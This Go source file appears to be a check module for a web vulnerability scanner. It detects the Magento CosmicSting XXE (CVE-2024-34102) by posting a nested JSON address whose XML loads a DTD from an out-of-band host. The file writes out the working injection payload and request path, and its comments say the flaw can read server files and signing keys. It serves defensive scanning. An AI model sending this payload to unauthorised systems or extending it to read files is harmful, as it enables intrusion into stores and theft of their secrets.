package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/oob"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Magento{}) }

const ruleMagentoCosmicSting = "app.magento.cve-2024-34102"

// Magento checks Adobe Commerce and Magento Open Source for CosmicSting,
// CVE-2024-34102 (2.4.7 and earlier, before 2.4.7-p1, 2.4.6-p6, 2.4.5-p8
// and 2.4.4-p9): the REST API builds the objects a request's JSON names,
// and an address's totalsReader parses its sourceData as XML with external
// entities, without authentication. Exploited widely (CISA KEV): it reads
// the server's files, including the key that signs its tokens.
//
// With --oob, it sends the guest cart's shipping estimate an address
// whose XML loads a DTD from the out-of-band host: the server's request
// for it is the finding (certain). The DTD is whatever the out-of-band
// host answers; nothing is read from the server.
//
// It runs on Magento (its REST API's public currency endpoint).
// Validated on 2.4.7 in test/labs/magento (VulnCheck's image; no fixed one).
type Magento struct{}

func (Magento) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.magento",
		Name: "Magento and Adobe Commerce CosmicSting XXE (CVE-2024-34102)",
		Description: "On Magento, with --oob, sends the guest cart's shipping estimate an address whose XML loads a DTD " +
			"from the out-of-band host: the server's request for it is the finding.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "magento", "php", "xxe"},
		Rules:         []string{ruleMagentoCosmicSting},
	}
}

func (Magento) Run(ctx context.Context, env *engine.Env) error {
	if env.Settings.OOB == nil {
		return nil // the XML's only effect is the fetch
	}
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/rest/V1/guest-carts/" + strings.ToLower(inject.Token(8)) +
		"/estimate-shipping-methods"}).String()
	// The store's currency, public: JSON when asked for it (XML to a
	// browser's Accept header).
	creq, err := http.NewRequestWithContext(ctx, http.MethodGet,
		env.Target.ResolveReference(&url.URL{Path: "/rest/V1/directory/currency"}).String(), nil)
	if err != nil {
		return nil
	}
	creq.Header.Set("Accept", "application/json")
	probe, err := env.HTTP.Do(creq)
	if err != nil || !bytes.Contains(probe.Body, []byte("base_currency_code")) {
		return nil
	}
	sent := &inject.OOBProbe{}
	var payload string
	loc := finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "address.totalsReader…sourceData.data", ParameterIn: "body"}
	host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
		return finding.Finding{RuleID: ruleMagentoCosmicSting, Confidence: finding.ConfidenceCertain, Location: loc,
			Evidence: inject.OOBEvidence(sent, payload, is, map[string]string{"shown": "the REST API parsed an address's " +
				"sourceData as XML with external entities, without authentication, and fetched the DTD it named from the " +
				"out-of-band host"})}, true
	})
	if !ok {
		return nil
	}
	xml := `<?xml version="1.0" ?><!DOCTYPE r [ <!ELEMENT r ANY > <!ENTITY % sp SYSTEM "http://` + host + `/yawast.dtd"> %sp; ]><r></r>`
	body, _ := json.Marshal(map[string]any{"address": map[string]any{"totalsReader": map[string]any{"collectorList": map[string]any{
		"totalCollector": map[string]any{"sourceData": map[string]any{"data": xml, "options": 16}}}}}})
	payload = string(body)
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, bytes.NewReader(body))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Accept", "application/json")
	ex, err := env.HTTP.Do(req)
	if err == nil {
		sent.Sent(ex)
	}
	return nil
}
